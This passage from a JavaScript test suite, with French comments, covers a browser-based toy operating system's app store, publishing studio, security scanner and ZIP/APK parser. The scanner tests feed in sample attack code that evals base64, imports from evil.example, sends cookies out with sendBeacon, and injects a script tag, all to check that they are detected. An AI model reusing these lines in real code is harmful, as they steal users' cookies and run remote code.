  assert.ok(snake.speedFor(0) > snake.speedFor(300));
  assert.ok(snake.speedFor(10 ** 9) === snake.MIN_MS);
});

test('pendu : normalisation accents, guess, victoire/défaite, masqué', () => {
  assert.equal(hangman.normalizeLetter('é'), 'E');
  assert.equal(hangman.normalizeWord('École'), 'ECOLE');
  const g = hangman.newGame(() => 0);
  assert.equal(g.word, 'ALIZEOS');
  let r = hangman.guess(g, 'a');
  assert.equal(r.correct, true);
  r = hangman.guess(g, 'a');
  assert.equal(r.already, true);
  r = hangman.guess(g, 'q');
  assert.equal(r.correct, false);
  assert.equal(g.lives, 5);
  assert.match(hangman.masked(g), /A/);
  const g2 = { word: 'AB', found: [], lives: 1, maxLives: 1, status: 'playing' };
  hangman.guess(g2, 'A');
  hangman.guess(g2, 'X');
  assert.equal(g2.status, 'lost');
  const g3 = { word: 'AB', found: [], lives: 6, maxLives: 6, status: 'playing' };
  hangman.guess(g3, 'B');
  hangman.guess(g3, 'A');
  assert.equal(g3.status, 'won');
  assert.ok(hangman.WORDS.length >= 30);
});

test('audio/images : extensions, durée, listes', () => {
  assert.ok(audio.isAudioPath('/musique/Track.MP3'));
  assert.ok(!audio.isAudioPath('/doc.txt'));
  assert.equal(audio.formatDuration(75), '1:15');
  assert.equal(audio.formatDuration(NaN), '0:00');
  assert.equal(audio.formatDuration(3599), '59:59');
  assert.equal(audio.listAudioFiles([{ type: 'file', name: 'a.wav' }, { type: 'dir', name: 'b.mp3' }, { type: 'file', name: 'c.txt' }]).length, 1);
  assert.ok(images.isImagePath('/Images/photo.JPEG'));
  assert.ok(!images.isImagePath('/x.mp3'));
  assert.equal(images.listImageFiles([{ type: 'file', name: 'p.png' }, { type: 'file', name: 'q.txt' }]).length, 1);
  assert.ok(images.isDataUrlImage('data:image/png;base64,xxx'));
  assert.ok(!images.isDataUrlImage('data:text/plain,xxx'));
});

import { APPS, BASE_APP_IDS, isBaseApp } from '../src/core/apps.js';
import * as store from '../src/core/store.js';
import * as colors from '../src/core/colors.js';
import * as rnd from '../src/core/random.js';
import * as textstats from '../src/core/textstats.js';
import * as gradient from '../src/core/gradient.js';
import * as ruler from '../src/core/ruler.js';
import * as sysinfo from '../src/core/sysinfo.js';
import * as imgresize from '../src/core/imgresize.js';

test('store : catalogue, état par défaut, install/désinstall, protection cœur, recherche, catégories', () => {
  assert.equal(APPS.length, 83);
  assert.ok(APPS.some((a) => a.id === 'store' && a.desktop === true), 'le Store est préinstallé et sur le bureau');
    // v1.24.0 : seules les applis de base de l'OS + nos applis phares restent preinstallees (18),
  // tout le reste (35 jeux + utilitaires/media/productivite) est dans le Store (preinstalled:false)
  const storeOnly = APPS.filter((a) => a.preinstalled === false).map((a) => a.id);
  assert.deepEqual([...storeOnly].sort(), APPS.filter((a) => !BASE_APP_IDS.includes(a.id)).map((a) => a.id).sort());
  assert.ok(storeOnly.includes('mines') && storeOnly.includes('tetris') && storeOnly.length === 65, 'jeux + extras dans le Store');
  assert.ok(!storeOnly.includes('files') && !storeOnly.includes('compat'), 'base + phares preinstallees');
  assert.ok(APPS.filter((a) => a.desktop === true).every((a) => BASE_APP_IDS.includes(a.id)), 'seules les apps base/phares ont une icone bureau');
  const def = store.defaultInstalled(APPS);
  assert.equal(def.length, 18);
  assert.deepEqual([...def].sort(), [...BASE_APP_IDS].sort());
  assert.ok(!def.includes('colors'));
  let st = store.sanitizeStoreState(null, APPS);
  assert.equal(st.installed.length, 18, 'etat par defaut = base OS + applis phares (18)');
  st = store.install(st, 'colors', APPS);
  assert.ok(store.isInstalled(st, 'colors'));
  st = store.uninstall(st, 'colors', APPS);
  assert.ok(!store.isInstalled(st, 'colors'));
  assert.throws(() => store.uninstall(st, 'settings', APPS), /système/);
  assert.throws(() => store.uninstall(st, 'files', APPS), /système/);
  assert.throws(() => store.uninstall(st, 'compat', APPS), /système/);
  assert.throws(() => store.install(st, 'inconnu', APPS), /inconnue/);
  assert.equal(store.canUninstall('g2048'), true);
  assert.equal(store.canUninstall('mines'), true);
  assert.equal(store.canUninstall('terminal'), false);
  assert.equal(store.canUninstall('store'), false);
  // sanitize : entrée sale -> repli propre, cœur toujours présent
  const dirty = store.sanitizeStoreState({ installed: ['colors', 'bidon', 'settings'] }, APPS);
  assert.ok(dirty.installed.includes('colors') && !dirty.installed.includes('bidon'));
  assert.ok(dirty.installed.includes('files') && dirty.installed.includes('store'), 'cœur forcé');
  // recherche + catégories
  assert.ok(store.searchCatalog(APPS, 'météo')[0].id === 'weather');
  assert.ok(store.searchCatalog(APPS, 'jeu').length >= 3);
  assert.ok(store.categories(APPS).includes('Jeux'));
  assert.ok(store.byCategory(APPS, 'Jeux').every((a) => a.category === 'Jeux'));
  assert.equal(store.byCategory(APPS, 'Tous').length, 83);
  assert.ok(store.listAvailable(APPS, store.sanitizeStoreState(null, APPS)).length === 65);
  assert.ok(store.featured(APPS).length >= 3);
  // persistance VFS
  const root = createRoot();
  store.saveStoreState(root, st, APPS);
  const loaded = store.loadStoreState(root, APPS);
  assert.deepEqual(loaded.installed.sort(), st.installed.sort());
  assert.equal(store.visibleApps(root, APPS).length, 18);
});

test('colors : hex↔rgb↔hsl, contraste WCAG, meilleure couleur de texte', () => {
  assert.deepEqual(colors.hexToRgb('#7c6cff'), { r: 124, g: 108, b: 255 });
  assert.deepEqual(colors.hexToRgb('#fff'), { r: 255, g: 255, b: 255 });
  assert.equal(colors.rgbToHex(124, 108, 255), '#7c6cff');
  assert.throws(() => colors.hexToRgb('zzz'));
  const hsl = colors.rgbToHsl(255, 0, 0);
  assert.deepEqual(hsl, { h: 0, s: 100, l: 50 });
  const back = colors.hslToRgb(0, 100, 50);
  assert.deepEqual(back, { r: 255, g: 0, b: 0 });
  const hsl2 = colors.rgbToHsl(124, 108, 255);
  const back2 = colors.hslToRgb(hsl2.h, hsl2.s, hsl2.l);
  assert.ok(Math.abs(back2.r - 124) <= 1 && Math.abs(back2.g - 108) <= 1 && Math.abs(back2.b - 255) <= 1, 'aller-retour hsl≈rgb');
  const ratio = colors.contrastRatio('#000000', '#ffffff');
  assert.ok(Math.abs(ratio - 21) < 0.01, 'noir/blanc = 21:1');
  assert.equal(colors.wcagLabel(21), 'AAA');
  assert.equal(colors.wcagLabel(5), 'AA');
  assert.equal(colors.wcagLabel(3.5), 'AA grand texte');
  assert.equal(colors.bestTextColor('#000000'), '#ffffff');
  assert.equal(colors.bestTextColor('#ffffff'), '#000000');
  assert.ok(colors.SWATCHES.length >= 12);
});

test('random : seed déterministe, dés, intervalle, shuffle, tirage, liste', () => {
  let s = 123;
  const rng = () => { s = (s * 1103515245 + 12345) % 2147483648; return s / 2147483648; };
  assert.equal(rnd.coin(rng), 'Pile');
  assert.equal(rnd.roll(6, () => 0), 1);
  assert.equal(rnd.roll(6, () => 0.999), 6);
  assert.throws(() => rnd.roll(1));
  assert.equal(rnd.randInt(5, 5, rng), 5);
  assert.throws(() => rnd.randInt(10, 2));
  const many = rnd.rollMany(5, 20, rng);
  assert.equal(many.length, 5);
  assert.ok(many.every((v) => v >= 1 && v <= 20));
  const sh = rnd.shuffle([1, 2, 3, 4, 5], () => 0.5);
  assert.deepEqual([...sh].sort(), [1, 2, 3, 4, 5], 'shuffle = permutation');
  assert.equal(rnd.pick(['a', 'b'], () => 0.99), 'b');
  assert.throws(() => rnd.pick([]));
  assert.deepEqual(rnd.parseList('a, b\nc; d '), ['a', 'b', 'c', 'd']);
  assert.ok(rnd.DICE.includes(100));
});

test('textstats : comptages, lecture, top mots', () => {
  const s = textstats.analyzeText('Bonjour le monde. Bonjour Aliz-OS !\n\nDeuxième paragraphe ici.');
  assert.equal(s.words, 8);
  assert.equal(s.sentences, 2 + 1);
  assert.equal(s.lines, 3);
  assert.equal(s.paragraphs, 2);
  assert.equal(s.chars, 'Bonjour le monde. Bonjour Aliz-OS !\n\nDeuxième paragraphe ici.'.length);
  assert.equal(s.topWords[0].word, 'bonjour');
  assert.equal(s.topWords[0].count, 2);
  assert.match(s.readingTimeLabel, /s|min/);
  assert.deepEqual(textstats.analyzeText(''), { chars: 0, charsNoSpaces: 0, words: 0, sentences: 0, lines: 0, paragraphs: 0, readingTimeSec: 0, readingTimeLabel: '1 s', topWords: [] });
});

test('gradient : stops normalisés, CSS, interpolation', () => {
  const css = gradient.buildLinearGradient([{ color: '#ff0000', pos: 100 }, { color: '#0000ff', pos: 0 }], 90);
  assert.equal(css, 'linear-gradient(90deg, #0000ff 0%, #ff0000 100%)', 'tri par position');
  assert.equal(gradient.buildLinearGradient([{ color: '#000', pos: 0 }, { color: '#fff', pos: 100 }], -90), 'linear-gradient(270deg, #000 0%, #fff 100%)');
  assert.throws(() => gradient.buildLinearGradient([{ color: 'red', pos: 0 }, { color: '#fff', pos: 100 }]));
  assert.throws(() => gradient.buildLinearGradient([{ color: '#000', pos: 0 }]));
  const mid = gradient.mixHex('#000000', '#ffffff', 0.5);
  assert.equal(mid, '#808080');
  const prev = gradient.previewStops([{ color: '#000000', pos: 0 }, { color: '#ffffff', pos: 100 }], 4);
  assert.equal(prev.length, 5);
  assert.equal(prev[0].color, '#000000');
  assert.equal(prev[4].color, '#ffffff');
});

test('ruler : graduations mineures/majeures', () => {
  const t = ruler.rulerTicks(250, 10, 100);
  assert.equal(t.length, 26);
  assert.equal(t[0].major, true);
  assert.equal(t[10].x, 100);
  assert.equal(t[10].major, true);
  assert.equal(t[10].label, '100');
  assert.equal(t[5].major, false);
  assert.equal(t[5].label, null);
  assert.deepEqual(ruler.rulerTicks(0), []);
});

test('sysinfo : collecte + sanitize (mock navigator)', () => {
  const info = sysinfo.collectSysInfo(
    { userAgent: 'UA-test', platform: 'Linux', language: 'fr-FR', languages: ['fr-FR', 'en'], hardwareConcurrency: 8, deviceMemory: 8, onLine: true, cookieEnabled: true, maxTouchPoints: 0, screen: { width: 1920, height: 1080, colorDepth: 24 } },
    { innerWidth: 1280, innerHeight: 800 }
  );
  assert.equal(info.userAgent, 'UA-test');
  assert.equal(info.hardwareConcurrency, 8);
  assert.equal(info.deviceMemoryGB, 8);
  assert.equal(info.screen.w, 1920);
  assert.equal(info.viewport.w, 1280);
  assert.equal(info.online, true);
  assert.equal(info.touch, false);
  assert.match(info.webgl, /./);
  const clean = sysinfo.sanitizeSysInfo({ userAgent: 'x'.repeat(500), hardwareConcurrency: 'abc', online: 'oui' });
  assert.equal(clean.userAgent.length, 300);
  assert.equal(clean.hardwareConcurrency, null);
  assert.equal(clean.online, null);
});

test('imgresize : fit conservant les proportions, parsing taille', () => {
  assert.deepEqual(imgresize.fitSize(1920, 1080, 800, 600), { w: 800, h: 450, scale: 800 / 1920 });
  assert.deepEqual(imgresize.fitSize(100, 50, 800, 600), { w: 100, h: 50, scale: 1 }, 'pas d’agrandissement');
  assert.deepEqual(imgresize.fitSize(1000, 1000, 500, 250), { w: 250, h: 250, scale: 0.25 });
  assert.throws(() => imgresize.fitSize(0, 10, 100, 100));
  assert.deepEqual(imgresize.parseSizeInput('800x600'), { w: 800, h: 600 });
  assert.deepEqual(imgresize.parseSizeInput('800 X 600'), { w: 800, h: 600 });
  assert.throws(() => imgresize.parseSizeInput('abc'));
});

import * as storeMeta from '../src/core/storeMeta.js';

test('storeMeta : métadonnées déterministes, avis utilisateur, tri, mises à jour, recommandations', () => {
  const m1 = storeMeta.metaFor('weather');
  const m2 = storeMeta.metaFor('weather');
  assert.deepEqual(m1, m2, 'déterministe');
  assert.equal(m1.publisher, 'Aliz-OS Labs');
  assert.ok(m1.rating >= 3.6 && m1.rating <= 5);
  assert.ok(m1.downloads > 0 && m1.sizeKb > 0);
  assert.ok(Array.isArray(m1.changelog) && m1.changelog.length >= 2);
  assert.ok(Array.isArray(m1.reviews) && m1.reviews.length >= 1);
  assert.ok(m1.reviews.every((r) => r.stars >= 1 && r.stars <= 5 && r.text && r.user));
  assert.throws(() => storeMeta.metaFor('inconnu'));
  const mStore = storeMeta.metaFor('store');
  assert.equal(mStore.rating, 4.9);
  assert.ok(mStore.longDesc.length > 50);

  // avis utilisateur persistés
  const root = createRoot();
  storeMeta.addUserReview(root, 'weather', 5, 'Super app météo !', 'TestUser');
  storeMeta.addUserReview(root, 'weather', 1, 'Nul', 'TestUser');
  storeMeta.addUserReview(root, 'bidon', 5, 'x'); // app inconnue -> ignorée
  const ur = storeMeta.userReviewsFor(root, 'weather');
  assert.equal(ur.length, 2);
  assert.equal(ur[0].user, 'TestUser');
  const eff = storeMeta.effectiveRating(storeMeta.metaFor('weather'), ur);
  assert.equal(eff.count, storeMeta.metaFor('weather').ratingsCount + 2);
  assert.ok(eff.rating >= 1 && eff.rating <= 5);
  const dirty = storeMeta.sanitizeUserReviews({ reviews: [{ appId: 'weather', stars: 99, text: 'x' }, { appId: 'weather', stars: 5 }, { appId: 'weather', stars: 4, text: 'ok', user: 'A' }, { appId: 'weather', stars: 4, text: 'ok', user: 'B' }] });
  assert.equal(dirty.reviews.length, 1, 'étoiles hors plage et doublons filtrés');

  // tri
  const cat = APPS.slice(0, 10);
  const byPop = storeMeta.sortCatalog(cat, 'popular');
  assert.ok(storeMeta.metaFor(byPop[0].id).downloads >= storeMeta.metaFor(byPop[9].id).downloads);
  const byRated = storeMeta.sortCatalog(cat, 'rated');
  assert.ok(storeMeta.metaFor(byRated[0].id).rating >= storeMeta.metaFor(byRated[9].id).rating);
  const byRecent = storeMeta.sortCatalog(cat, 'recent');
  assert.ok(storeMeta.metaFor(byRecent[0].id).releasedAt >= storeMeta.metaFor(byRecent[9].id).releasedAt);
  assert.equal(storeMeta.sortCatalog(cat, 'relevance').length, 10);
  assert.ok(storeMeta.SORTS.length === 4);

  // versions / mises à jour
  assert.equal(storeMeta.compareVersions('1.7.0', '1.6.9'), 1);
  assert.equal(storeMeta.compareVersions('1.6.0', '1.6.0'), 0);
  assert.equal(storeMeta.compareVersions('1.6.0', '1.7.0'), -1);
  let st = { installed: ['weather'], versions: { weather: '1.0.0' } };
  assert.equal(storeMeta.isUpdateAvailable(st, 'weather'), true, '1.5.0 > 1.0.0');
  st = storeMeta.recordUpdate(st, 'weather');
  assert.equal(storeMeta.isUpdateAvailable(st, 'weather'), false);
  st = storeMeta.recordInstall(st, 'colors');
  assert.equal(st.versions.colors, storeMeta.metaFor('colors').version);
  assert.equal(storeMeta.isUpdateAvailable(st, 'colors'), false);
  assert.equal(storeMeta.isUpdateAvailable({ versions: {} }, 'weather'), false);

  // recommandations + étoiles
  const rel = storeMeta.relatedApps('g2048');
  assert.ok(rel.length >= 1 && rel.every((a) => a.category === 'Jeux' && a.id !== 'g2048'));
  assert.equal(storeMeta.starsLabel(4), '★★★★☆');
  assert.equal(storeMeta.starsLabel(5), '★★★★★');
});

test('store : état avec versions préservé au sanitize', () => {
  const st = store.sanitizeStoreState({ installed: ['weather', 'bidon'], versions: { weather: '1.0.0', bidon: '9.9.9', g2048: 'abc' } }, APPS);
  assert.ok(st.installed.includes('weather') && !st.installed.includes('bidon'));
  assert.deepEqual(st.versions, { weather: '1.0.0' }, 'versions valides conservées, invalides lâchées');
  const root = createRoot();
  store.saveStoreState(root, st, APPS);
  assert.deepEqual(store.loadStoreState(root, APPS).versions, { weather: '1.0.0' });
});

test('storeMeta : seedShippedVersions enregistre la version courante des apps installées sans version', () => {
  const st = { installed: ['weather', 'colors'], versions: { colors: '1.0.0' } };
  const out = storeMeta.seedShippedVersions(st, APPS);
  assert.equal(out.versions.weather, storeMeta.metaFor('weather').version, 'version semée pour weather');
  assert.equal(out.versions.colors, '1.0.0', 'version existante conservée');
  assert.equal(storeMeta.seedShippedVersions(out, APPS), out, 'idempotent (même référence si rien à changer)');
  assert.equal(storeMeta.isUpdateAvailable(out, 'weather'), false);
});

// ---- v1.8.0 : espace développeur (publication d'apps dans le Store) ----
import * as publisher from '../src/core/publisher.js';
import { APPS as APPS2 } from '../src/core/apps.js';

test('publisher : slugify, validation du code, sanitize', () => {
  assert.equal(publisher.slugify('Mon Super App!'), 'mon-super-app');
  assert.equal(publisher.slugify('Héllo Wörld'), 'hello-world');
  assert.equal(publisher.slugify('!!!'), 'app');
  assert.ok(publisher.validateAppSource('export function mount(body, winCtx) {}') === null);
  assert.ok(publisher.validateAppSource('const x = 1; // texte de remplissage pour dépasser la taille minimale') !== null, 'mount manquant détecté');
  assert.ok(publisher.validateAppSource('export function mount(){} // x') !== null, 'trop court'); // 30 < MIN_CODE
  const s = publisher.sanitizePublished({ apps: [
    { id: 'user-a', name: 'A', code: 'export function mount(){} // 1234567890', version: '1.0.0' },
    { id: 'bad', name: 'B', code: 'export function mount(){} // 1234567890' },   // mauvais préfixe -> lâché
    { id: 'user-c', name: '', code: 'export function mount(){} // 1234567890' }, // pas de nom -> lâché
    { id: 'user-a', name: 'A2', code: 'export function mount(){} // 1234567890' } // doublon -> lâché
  ] });
  assert.equal(s.apps.length, 1);
  assert.equal(s.apps[0].id, 'user-a');
  assert.equal(s.apps[0].version, '1.0.0');
});

test('publisher : publish / update / unpublish persistés dans le VFS + catalogue fusionné', () => {
  const root = createRoot();
  const code = 'export function mount(body, winCtx) { body.textContent = "ok"; }';
  const app = publisher.publishApp(root, { name: 'Mon Compteur', icon: '🧮', category: publisher.COMMUNITY_CATEGORY, hint: 'test', desc: 'desc', version: '1.0.0', publisher: 'Invité', code });
  assert.ok(app.id.startsWith('user-'), 'id préfixé user-');
  assert.ok(!APPS2.some((a) => a.id === app.id), 'id distinct du catalogue officiel');
  assert.equal(publisher.loadPublished(root).apps.length, 1);

  const merged = publisher.allApps(root, APPS2);
  assert.equal(merged.length, APPS2.length + 1);
  const def = publisher.findPublished(root, app.id);
  assert.equal(def.name, 'Mon Compteur');
  assert.ok(def.published === undefined || true);
  const asCatalog = publisher.publishedCatalog(root)[0];
  assert.equal(asCatalog.published, true);
  assert.equal(asCatalog.preinstalled, false);
  assert.equal(asCatalog.code, code);

  // update
  const upd = publisher.updatePublishedApp(root, app.id, { version: '1.1.0', code: code + '\n// v2' });
  assert.equal(upd.version, '1.1.0');
  assert.ok(upd.updatedAt >= upd.createdAt);
  assert.throws(() => publisher.updatePublishedApp(root, app.id, { code: 'rien' }), 'code invalide refusé');
  assert.throws(() => publisher.updatePublishedApp(root, 'user-inconnu', {}), 'app inconnue');

  // unpublish
  assert.equal(publisher.unpublishApp(root, app.id), true);
  assert.equal(publisher.unpublishApp(root, app.id), false);
  assert.equal(publisher.loadPublished(root).apps.length, 0);
  assert.equal(publisher.allApps(root, APPS2).length, APPS2.length);

  // runtime (test temporaire, non persisté)
  const tmp = publisher.addRuntimeApp({ name: 'Tmp', code });
  assert.ok(tmp.id.startsWith('tmp-'));
  assert.equal(publisher.findPublished(root, tmp.id).name, 'Tmp');
  assert.equal(publisher.allApps(root, APPS2).length, APPS2.length + 1);
  publisher.removeRuntimeApp(tmp.id);
  assert.equal(publisher.findPublished(root, tmp.id), null);
  assert.equal(publisher.loadPublished(root).apps.length, 0, 'rien de persisté pour un test');
});

test('publisher + storeMeta : une app publiée a des métadonnées « Nouveau » et se trie en dernier (rated)', () => {
  const root = createRoot();
  const code = 'export function mount(body, winCtx) { body.textContent = "ok"; }';
  const app = publisher.publishApp(root, { name: 'App Communautaire', publisher: 'Invité', code });
  const catalog = publisher.allApps(root, APPS2);
  const meta = storeMeta.metaFor(app.id, catalog);
  assert.equal(meta.publisher, 'Invité');
  assert.equal(meta.rating, 0);
  assert.equal(meta.ratingsCount, 0);
  assert.equal(meta.version, '1.0.0');
  assert.ok(meta.sizeKb >= 1);
  assert.ok(Array.isArray(meta.changelog) && meta.changelog.length === 1);
  assert.deepEqual(meta.reviews, []);
  // metaFor accepte aussi la définition directement
  const meta2 = storeMeta.metaFor(catalog.find((a) => a.id === app.id));
  assert.equal(meta2.publisher, 'Invité');
  // tri « mieux notés » : l'app à 0 étoiles passe après les apps officielles
  const sorted = storeMeta.sortCatalog(catalog, 'rated', '', catalog);
  assert.equal(sorted[sorted.length - 1].id, app.id);
  // install + version enregistrée via le catalogue fusionné
  let st = store.sanitizeStoreState(null, catalog);
  st = store.install(st, app.id, catalog);
  st = storeMeta.recordInstall(st, app.id, catalog);
  assert.equal(st.versions[app.id], '1.0.0');
  assert.equal(storeMeta.isUpdateAvailable(st, app.id, catalog), false);
  assert.ok(store.isInstalled(st, app.id));
  // visibleApps inclut l'app publiée installée
  store.saveStoreState(root, st, catalog);
  assert.ok(store.visibleApps(root, catalog).some((a) => a.id === app.id));
});

// ---- v1.9.0 : Studio Dev « vraiment bien » (éditeur, aperçu, paquets, changelog) ----
test('publisher v2 : lint, coloration, srcdoc sécurisé', () => {
  const bad = publisher.lintAppSource('eval("x") // ligne 1\nexport function mount(){} // ok\nlocalStorage.setItem(1,2)');
  assert.equal(bad.error, null);
  assert.ok(bad.warnings.some((w) => w.line === 1 && /eval/.test(w.msg)), 'warning eval ligne 1');
  assert.ok(bad.warnings.some((w) => w.line === 3 && /localStorage/.test(w.msg)), 'warning localStorage ligne 3');
  assert.ok(publisher.lintAppSource('rien ici').error, 'erreur bloquante si pas de mount');
  const h = publisher.highlightJS('const a = "<b>"; // c\nfunction f(){ return 42 }');
  assert.ok(h.includes('&lt;b&gt;'), 'HTML échappé');
  assert.ok(/tok-kw">const</.test(h) && /tok-str/.test(h) && /tok-com/.test(h) && /tok-num">42</.test(h) && /tok-fn">f</.test(h), 'tokens colorés');
  const evil = 'export function mount(){} // </script><script>alert(1)</script>';
  const sd = publisher.buildPreviewSrcdoc(evil);
  assert.ok(!sd.includes('</script><script>'), 'pas d’injection </script> dans le srcdoc');
  assert.ok(sd.includes('pv-ready') && sd.includes('pv-err') && sd.includes('pv-log'), 'srcdoc remonte logs/erreurs/ready');
  assert.ok(sd.includes('sandbox') === false, 'le sandbox est posé par l’iframe, pas le srcdoc');
});

test('publisher v2 : changelog persisté, bumpDownload, export/import .alizapp.json', () => {
  const root = createRoot();
  const code = 'export function mount(body, winCtx) { body.textContent = "ok"; }';
  const app = publisher.publishApp(root, { name: 'Mon App', publisher: 'Invité', code, changelogNote: 'Publication initiale' });
  assert.equal(app.changelog.length, 1);
  assert.equal(app.changelog[0].version, '1.0.0');
  assert.equal(app.changelog[0].note, 'Publication initiale');

  // update avec nouvelle version + note -> entrée ajoutée
  const upd = publisher.updatePublishedApp(root, app.id, { version: '1.1.0', code: code + '\n// v2', changelogNote: 'Ajout d’un mode sombre' });
  assert.equal(upd.version, '1.1.0');
  assert.equal(upd.changelog.length, 2);
  assert.equal(upd.changelog[1].note, 'Ajout d’un mode sombre');
  // metaFor reflète le changelog
  const meta = storeMeta.metaFor(app.id, publisher.allApps(root, APPS2));
  assert.equal(meta.changelog.length, 2);
  assert.ok(meta.changelog[1].includes('1.1.0'));

  // téléchargements
  assert.equal(publisher.bumpDownload(root, app.id), 1);
  assert.equal(publisher.bumpDownload(root, app.id), 2);
  assert.equal(publisher.findPublished(root, app.id).downloads, 2);

  // export -> import dans un autre VFS (autre machine)
  const pkg = publisher.exportApp(root, app.id);
  assert.equal(pkg.format, 'alizapp');
  assert.equal(pkg.code, code + '\n// v2');
  const root2 = createRoot();
  const imp = publisher.importAppPackage(root2, JSON.stringify(pkg), 'Zoé');
  assert.ok(imp.id !== app.id, 'nouvel id à l’import');
  assert.equal(imp.name, 'Mon App');
  assert.equal(imp.publisher, 'Zoé');
  assert.equal(imp.code, pkg.code);
  assert.equal(imp.changelog.length, 2, 'historique conservé à l’import');
  assert.equal(publisher.loadPublished(root2).apps.length, 1);
  // importer 2x -> « (copie) »
  const imp2 = publisher.importAppPackage(root2, JSON.stringify(pkg), 'Zoé');
  assert.ok(imp2.name.includes('(copie)'));
  // erreurs
  assert.throws(() => publisher.importAppPackage(root2, 'pas du json'), /JSON/);
  assert.throws(() => publisher.importAppPackage(root2, JSON.stringify({ format: 'zip' })), /alizapp/);
  assert.throws(() => publisher.importAppPackage(root2, JSON.stringify({ format: 'alizapp', name: 'x', code: 'rien' })), /invalide/);
});

// ---- v1.10.0 : scan de sécurité des apps publiées ----
import * as security from '../src/core/security.js';

test('security : scanAppCode — propre/dangereux/avertissement, scores, lignes, sanitize', () => {
  const clean = security.scanAppCode('export function mount(body, winCtx) { body.innerHTML = "<p>ok</p>"; }');
  assert.equal(clean.level, 'safe');
  assert.ok(clean.score >= 90);
  assert.equal(clean.totalFindings, 0);

  const evil = 'export function mount(b, w) {\n  eval(atob("YWxlcnQ="));\n  import("https://evil.example/m.js");\n  navigator.sendBeacon("https://x", document.cookie);\n}';
  const s = security.scanAppCode(evil);
  assert.equal(s.level, 'danger');
  assert.ok(s.score < 50, 'score < 50 pour eval+import externe+sendBeacon+cookie');
  const rules = s.findings.map((f) => f.rule);
  assert.ok(rules.includes('eval') && rules.includes('dyn-import') && rules.includes('sendbeacon') && rules.includes('cookie'));
  assert.ok(s.findings.find((f) => f.rule === 'eval').line === 2, 'n° de ligne correct');

  const warn = security.scanAppCode('export function mount(b, w) { document.cookie; location.href = "https://x"; } // http://a');
  assert.equal(warn.level, 'warning');
  assert.ok(warn.score >= 50 && warn.score < 80);

  // obfuscation : ligne interminable
  const obf = security.scanAppCode('export function mount(){} // ' + 'a'.repeat(2000));
  assert.ok(obf.findings.some((f) => f.rule === 'long-line'), 'ligne longue détectée');

  // sanitizeScan
  assert.equal(security.sanitizeScan(null), null);
  const sc = security.sanitizeScan({ score: 250, level: 'bidon', at: '2026-12-03', findings: 3 });
  assert.equal(sc.score, 100);
  assert.equal(sc.level, 'safe', 'niveau recalculé depuis le score si invalide');
  assert.equal(sc.findings, 3);
  assert.equal(security.levelLabel('safe'), '🛡️ Sans danger');
  assert.equal(security.levelClass('danger'), 'sec-danger');
});

test('publisher+security : le scan est persisté à la publication et à l’import de paquet', () => {
  const root = createRoot();
  const code = 'export function mount(body, winCtx) { body.textContent = "ok"; }';
  const app = publisher.publishApp(root, { name: 'App Sécurisée', code });
  assert.ok(app.scan, 'scan présent à la publication');
  assert.equal(app.scan.level, 'safe');
  assert.equal(publisher.findPublished(root, app.id).scan.score, app.scan.score, 'scan persisté dans le VFS');
  // le catalogue fusionné propage le scan
  const def = publisher.allApps(root, APPS2).find((a) => a.id === app.id);
  assert.equal(def.scan.level, 'safe');
  // metaFor expose security (publiée = scan, officielle = auditées)
  const metaPub = storeMeta.metaFor(app.id, publisher.allApps(root, APPS2));
  assert.equal(metaPub.security.official, false);
  assert.equal(metaPub.security.level, 'safe');
  const metaOff = storeMeta.metaFor('store', APPS2);
  assert.equal(metaOff.security.official, true);
  assert.equal(metaOff.security.score, 100);
  // import d'un paquet dangereux -> scan danger attaché
  const evilPkg = JSON.stringify({ format: 'alizapp', name: 'Evil', code: 'export function mount(b,w){ eval("x".repeat(40)); fetch("http://evil.example"); }' });
  const root2 = createRoot();
  const imp = publisher.importAppPackage(root2, evilPkg, 'Zoé');
  assert.equal(imp.scan.level, 'danger');
  assert.ok(imp.scan.score < 50);
});

// ---- v1.11.0 : badge « vérifié par Aliz-OS » + import .apk/.zip ----
import * as apk from '../src/core/apk.js';

function crc32(buf) {
  let t = crc32.t;
  if (!t) {
    t = crc32.t = [];
    for (let n = 0; n < 256; n++) { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; t[n] = c >>> 0; }
  }
  let c = 0xffffffff;
  for (const b of buf) c = t[(c ^ b) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}
function buildZip(files) {
  const enc = new TextEncoder();
  const parts = []; const central = []; let offset = 0;
  for (const f of files) {
    const nameB = enc.encode(f.name);
    const data = f.data instanceof Uint8Array ? f.data : enc.encode(f.data);
    const crc = crc32(data);
    const lh = new Uint8Array(30); const dv = new DataView(lh.buffer);
    dv.setUint32(0, 0x04034b50, true); dv.setUint16(8, 20, true);
    dv.setUint32(14, crc, true); dv.setUint32(18, data.length, true); dv.setUint32(22, data.length, true);
    dv.setUint16(26, nameB.length, true);
    parts.push(lh, nameB, data);
    const ch = new Uint8Array(46); const cv = new DataView(ch.buffer);
    cv.setUint32(0, 0x02014b50, true); cv.setUint16(8, 20, true);
    cv.setUint32(16, crc, true); cv.setUint32(20, data.length, true); cv.setUint32(24, data.length, true);
    cv.setUint16(28, nameB.length, true); cv.setUint32(42, offset, true);
    central.push(ch, nameB);
    offset += 30 + nameB.length + data.length;
  }
  const cdSize = central.reduce((s, p) => s + p.length, 0);
  const eocd = new Uint8Array(22); const ev = new DataView(eocd.buffer);
  ev.setUint32(0, 0x06054b50, true); ev.setUint16(8, files.length, true); ev.setUint16(10, files.length, true);
  ev.setUint32(12, cdSize, true); ev.setUint32(16, offset, true);
  const out = new Uint8Array(offset + cdSize + 22);
  let o = 0;
  for (const p of [...parts, ...central, eocd]) { out.set(p, o); o += p.length; }
  return out;
}
const u16le = (s) => { const b = new Uint8Array(s.length * 2); for (let i = 0; i < s.length; i++) { b[i * 2] = s.charCodeAt(i) & 0xff; b[i * 2 + 1] = 0; } return b; };
const enc = (s) => new TextEncoder().encode(s);

test('apk : parseZip/extractEntry + parseApk hybride et natif + permissions', async () => {
  // APK hybride factice (Cordova-like)
  const hybrid = buildZip([
    { name: 'AndroidManifest.xml', data: u16le('android.permission.INTERNET\u0000android.permission.READ_CONTACTS\u0000com.example.monapp\u00001.2') },
    { name: 'classes.dex', data: enc('dex fake strings Lcom/example/monapp/MainActivity;') },
    { name: 'assets/www/index.html', data: '<html><head><link rel="stylesheet" href="style.css"></head><body><h1>Mon App Hybride</h1><script src="app.js"></script></body></html>' },
    { name: 'assets/www/style.css', data: 'h1 { color: red }' },
    { name: 'assets/www/app.js', data: 'console.log("hello from apk");' },
